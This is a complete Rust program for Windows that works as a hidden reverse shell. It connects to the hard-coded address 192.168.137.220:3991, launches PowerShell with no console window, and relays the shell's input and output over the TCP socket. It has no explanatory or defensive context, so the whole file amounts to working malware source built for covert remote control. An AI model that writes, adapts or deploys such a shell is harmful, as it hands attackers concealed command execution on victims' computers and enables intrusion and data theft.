#![windows_subsystem = "windows"]
use std::io::{self, Read, Write};
use std::net::TcpStream;
use std::process::{Command, Stdio};
use std::thread;

use std::os::windows::process::CommandExt;

fn main() {
    let addr = "192.168.137.220:3991";
    
    if let Ok(mut stream) = TcpStream::connect(addr) {
        let mut child = Command::new("powershell.exe")
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .creation_flags(0x08000000)
            .spawn()
            .expect("Error");

        let mut stdin = child.stdin.take().expect("error stdin");
        let mut stdout = child.stdout.take().expect("error stdout");
        let mut stderr = child.stderr.take().expect("error stderr");

        let mut socket_reader = stream.try_clone().expect("Error clonar stream");
        let mut socket_writer = stream;

        thread::spawn(move || {
            let _ = io::copy(&mut socket_reader, &mut stdin);
        });

        let mut socket_out = socket_writer.try_clone().expect("Error clon");
        thread::spawn(move || {
            let _ = io::copy(&mut stdout, &mut socket_out);
        });

        thread::spawn(move || {
            let _ = io::copy(&mut stderr, &mut socket_writer);
        });

        let _ = child.wait();
    }
}